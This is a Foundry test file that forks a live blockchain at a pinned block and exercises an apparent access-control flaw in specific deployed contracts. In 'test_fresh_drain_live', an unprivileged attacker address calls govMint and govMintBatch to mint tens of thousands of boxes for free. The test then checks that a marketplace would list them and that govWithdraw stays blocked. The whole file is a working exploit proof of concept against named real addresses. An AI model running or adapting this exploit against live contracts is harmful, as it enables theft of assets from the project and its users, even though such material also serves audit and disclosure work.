// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test} from "forge-std/Test.sol";
interface IERC1155B { function balanceOf(address,uint256) external view returns(uint256); }
interface IERC20B { function balanceOf(address) external view returns(uint256); }
interface IOpB {
    function govMint(address,uint256,uint256) external;
    function govMintBatch(address,uint256[] calldata,uint256[] calldata) external;
    function govWithdraw(uint256,address) external;
    function paused() external view returns(bool);
    function maxAmount() external view returns(uint256);
    function boxTypes(uint256) external view returns(string memory,uint256,uint256,uint256,uint256,uint256,address,bool);
}
interface IMktB {
    function nfts(address) external view returns(bool,bool);
    function getNoListings() external view returns(uint256);
    function offerOperating() external view returns(bool);
    function listingOperating() external view returns(bool);
    function marketTreasury(address) external view returns(uint256);
}
contract FreshExtraTest is Test {
    uint256 constant PIN = 142305078;
    address constant ATTACKER = address(0xBEEF);
    address constant OP = 0xc81C42411c65eD25FE70dc2661D7b0374E51b1a7;
    address constant BOX = 0xA80baC5965c4b2393a20Df13E99646159cBDaCAA;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant MKT = 0x5AFeD82daEdc7Fb94FF3Bc3fC81D46dd2F65D5E9;
    address constant MTS = 0x496cC0b4ee12Aa2AC4c42E93067484e7Ff50294b;
    function setUp() public { vm.createSelectFork(vm.envString("FORK_URL"), PIN); }
    function test_fresh_drain_live() public {
        emit log_named_uint("pin_block", block.number);
        emit log_named_uint("USDT_operator_before", IERC20B(USDT).balanceOf(OP));
        uint256 usdtBefore = IERC20B(USDT).balanceOf(ATTACKER);
        emit log_named_uint("USDT_attacker_before", usdtBefore);
        emit log_named_uint("maxAmount", IOpB(OP).maxAmount());
        require(!IOpB(OP).paused(), "paused");
        uint256[] memory ids=new uint256[](3); ids[0]=0; ids[1]=1; ids[2]=2;
        uint256[] memory amts=new uint256[](3); amts[0]=9897; amts[1]=9967; amts[2]=9966;
        vm.prank(ATTACKER);
        IOpB(OP).govMintBatch(ATTACKER, ids, amts);
        emit log_named_uint("attacker_box0", IERC1155B(BOX).balanceOf(ATTACKER,0));
        emit log_named_uint("attacker_box1", IERC1155B(BOX).balanceOf(ATTACKER,1));
        emit log_named_uint("attacker_box2", IERC1155B(BOX).balanceOf(ATTACKER,2));
        emit log_named_uint("USDT_attacker_after", IERC20B(USDT).balanceOf(ATTACKER));
        emit log_named_uint("USDT_operator_after", IERC20B(USDT).balanceOf(OP));
        require(IERC20B(USDT).balanceOf(ATTACKER)==usdtBefore,"spent usdt");
        require(IERC20B(USDT).balanceOf(OP)==837117900000000000000,"operator usdt changed");
        // marketplace checks
        (bool allowed1155, bool is1155)=IMktB(MKT).nfts(BOX);
        emit log_named_uint("mkt_boxv3_allowed", allowed1155?1:0);
        emit log_named_uint("mkt_boxv3_is1155", is1155?1:0);
        emit log_named_uint("mkt_listings", IMktB(MKT).getNoListings());
        emit log_named_uint("mkt_offerOperating", IMktB(MKT).offerOperating()?1:0);
        emit log_named_uint("mkt_treasury_MTS", IMktB(MKT).marketTreasury(MTS));
        // confirm govWithdraw still reverts
        vm.prank(ATTACKER);
        vm.expectRevert();
        IOpB(OP).govWithdraw(0, USDT);
        emit log_named_uint("govWithdraw_reverted", 1);
    }
    function test_govMint_single_and_batch_caps() public {
        vm.prank(ATTACKER);
        IOpB(OP).govMint(ATTACKER, 0, 10);
        require(IERC1155B(BOX).balanceOf(ATTACKER,0)==10,"single mint");
        // second batch with full remaining fails if exceeds supply
        uint256[] memory ids=new uint256[](1); ids[0]=0;
        uint256[] memory amts=new uint256[](1); amts[0]=9898; // remaining 9887
        vm.prank(ATTACKER);
        vm.expectRevert();
        IOpB(OP).govMintBatch(ATTACKER, ids, amts);
        emit log_named_uint("supply_cap_enforced",1);
    }
}
